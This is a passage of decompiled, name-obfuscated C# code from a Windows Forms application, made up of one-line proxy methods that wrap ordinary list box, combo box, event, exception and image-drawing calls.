	static void _200C_202C_206C_202B_206F_206A_200B_202B_206C_202B_206B_200F_202E_202C_202A_200E_200E_206D_200D_200D_206B_200F_202A_200C_206C_206E_206E_206B_202C_200F_200D_200E_200C_202C_200F_202B_200C_206F_202C_206D_202E(ListBox P_0, bool P_1)
	{
		P_0.IntegralHeight = P_1;
	}

	static CheckedListBox.ObjectCollection _206B_202D_202B_202A_206B_206A_200B_206A_202A_202C_206A_206C_206A_200B_206A_200D_206D_206C_200D_206D_200D_200E_206F_200D_202D_200E_200B_200C_206E_200B_206B_200F_202B_200E_206D_200B_206D_202C_202E_202D_202E(CheckedListBox P_0)
	{
		return P_0.Items;
	}

	static int _200E_202A_206C_206B_202B_202E_206F_200F_206A_206B_202A_202B_200B_206C_200D_200B_206E_202D_206A_200F_202E_202B_202B_206F_200E_200D_206F_202D_202C_202A_206B_206A_206E_200E_202B_206B_202D_200E_206F_200C_202E(CheckedListBox.ObjectCollection P_0, object P_1, bool P_2)
	{
		return P_0.Add(P_1, P_2);
	}

	static void _206F_202D_202E_202E_206C_206D_200F_200B_200B_202C_202C_206B_206C_202D_206C_202C_206B_200F_202A_200F_206A_200F_200B_202C_206A_202D_206F_206B_206B_202B_200F_206F_200E_202A_200B_200B_206D_206E_202E_206E_202E(CheckedListBox P_0, ItemCheckEventHandler P_1)
	{
		P_0.ItemCheck += P_1;
	}

	static void _200C_206F_206F_206C_200F_206A_202E_206F_200D_202C_206C_202D_206A_206B_202E_202D_200E_200F_200E_200C_202B_206A_202D_202D_200C_202B_202A_202A_206C_200F_200C_202E_202E_200F_202B_206B_200C_206E_206B_206A_202E(Form P_0, FormClosingEventHandler P_1)
	{
		P_0.FormClosing += P_1;
	}

	static void _200B_202E_202B_206D_202B_200B_206E_202D_200F_206E_206B_200E_200B_200E_202A_206A_206E_206F_206E_202E_206A_200C_206F_202D_202C_206A_200E_206A_202E_206E_206B_200B_202A_202E_202D_202C_206A_202A_206D_206A_202E(ComboBox P_0, ComboBoxStyle P_1)
	{
		P_0.DropDownStyle = P_1;
	}

	static void _206C_206E_202D_206E_206A_206C_200C_200B_206D_206D_206D_202C_206D_202D_202E_200F_202C_206F_202D_202A_206D_202D_202A_200B_200C_206E_206D_206D_206A_202D_206B_200C_200E_202B_200D_200D_206C_206C_206E_202B_202E(ComboBox P_0, FlatStyle P_1)
	{
		P_0.FlatStyle = P_1;
	}

	static void _200B_206F_202C_206F_202B_200E_202A_202D_206C_200E_200B_202D_206C_206F_200D_206F_206C_202E_200F_206D_200F_202C_202B_200B_202C_200D_202C_200F_206B_206F_200B_206E_200E_206D_206D_206C_206E_200D_202E_200D_202E(ComboBox P_0, DrawMode P_1)
	{
		P_0.DrawMode = P_1;
	}

	static void _200E_200F_200E_202D_206D_206E_202C_202A_200D_200E_206E_206D_200D_202E_206F_206A_206C_206C_206B_206D_202C_200C_206F_206E_202C_200B_200E_206B_200D_202A_206A_200B_202B_206D_200E_206E_200B_200B_206A_206F_202E(ComboBox P_0, int P_1)
	{
		P_0.ItemHeight = P_1;
	}

	static void _202E_206F_202E_202A_200F_206B_200E_206E_206C_206E_206A_206E_202A_206D_202A_202B_200D_206C_206B_206A_202C_202B_200C_206C_206A_202D_202A_202B_206D_200B_202A_206D_202A_206E_206B_206C_200B_200B_206E_206D_202E(ComboBox P_0, DrawItemEventHandler P_1)
	{
		P_0.DrawItem += P_1;
	}

	static Exception _200F_206C_206F_206C_202A_206E_206D_202E_202C_206C_200C_200C_206F_206D_206D_200D_206A_200C_202A_206A_206B_206D_206E_206E_206A_200D_202D_200E_200D_200B_202D_200E_206E_206D_206B_200F_202D_200F_202D_200F_202E(ThreadExceptionEventArgs P_0)
	{
		return P_0.Exception;
	}

	static object _200C_202E_200E_206E_202A_202E_202D_206C_202B_206F_200C_206E_200F_202B_200F_200D_206C_206A_200C_202B_202E_206D_202C_200C_202C_206D_206D_200E_202A_206F_206B_202A_202C_206D_200C_206D_200E_200D_200D_206E_202E(UnhandledExceptionEventArgs P_0)
	{
		return P_0.ExceptionObject;
	}

	static void _206B_202A_206C_200F_206A_206A_206A_202A_202A_200C_200B_202C_200E_202A_206D_202D_202C_202C_200E_206D_202D_206C_200B_206E_202E_202A_202A_202C_200D_200D_202B_206E_206A_206B_206B_200F_206B_206B_206C_206A_202E(GraphicsPath P_0, int P_1, int P_2, int P_3, int P_4)
	{
		P_0.AddEllipse(P_1, P_2, P_3, P_4);
	}

	static void _206C_206E_200F_200B_206E_200B_206A_200E_202B_200E_206F_200D_206E_202D_200C_200B_202C_206F_206B_200E_202B_206A_206C_206D_200C_206F_206D_202A_202C_200F_206C_200F_206A_200E_206F_206D_200E_206D_200F_206A_202E(GraphicsPath P_0)
	{
		P_0.Dispose();
	}

	static int _206D_200F_206F_200C_202D_202A_206D_206C_206A_206D_206B_200B_202A_202B_206B_202E_202C_206C_202D_202B_202D_202C_206A_206F_200F_202C_206E_202A_202C_206A_206B_206D_206B_200C_202D_206C_200B_200B_200B_206D_202E(Image P_0)
	{
		return P_0.Width;
	}

	static int _202A_202C_202D_200C_206C_202A_206E_206B_200E_200F_202D_200B_202E_206A_206B_200F_206B_206F_202C_206F_200D_206E_206C_200C_202C_200D_200E_200C_206C_206E_202D_202B_200E_206F_202C_202B_200C_202D_202E_202D_202E(Image P_0)
	{
		return P_0.Height;
	}

	static int _202D_206B_202B_200C_202A_202E_202A_200F_202D_202A_206A_202C_206C_200E_206F_200F_202A_200D_202A_200D_202B_200F_202A_206F_202B_206F_206B_200B_200D_206A_200F_202B_200F_200B_206D_206D_200F_202C_200D_200E_202E(int P_0, int P_1)
	{
		return Math.Min(P_0, P_1);
	}

	static Bitmap _202A_202A_202D_206A_202B_202A_200E_200D_200F_206F_206A_206E_202A_206B_206F_206E_202B_200F_202A_206D_200F_200C_202E_202D_202A_206A_206F_206A_200E_202D_202B_200D_202D_206F_206D_202C_202B_200F_202A_206E_202E(int P_0, int P_1)
	{
		return new Bitmap(P_0, P_1);
	}

	static Graphics _206B_200B_200E_206F_200B_200B_206A_202C_206E_200F_202D_200E_200E_206F_202B_206E_200D_202E_202C_202E_202C_206F_206E_202B_200D_200C_206B_202A_200E_202D_202E_202A_200F_202B_200B_202C_206A_202D_206E_206E_202E(Image P_0)
	{
		return Graphics.FromImage(P_0);
	}

	static void _202C_200B_206C_206E_202B_206A_206F_202C_202A_200F_200F_206D_206E_202D_200B_202D_202A_202B_206E_200D_200D_206B_202E_206D_206F_206B_206B_200E_200F_202E_206F_200E_202A_202A_200F_202B_206F_202D_206F_202B_202E(Graphics P_0, Image P_1, Rectangle P_2, Rectangle P_3, GraphicsUnit P_4)
	{
		P_0.DrawImage(P_1, P_2, P_3, P_4);
	}
}
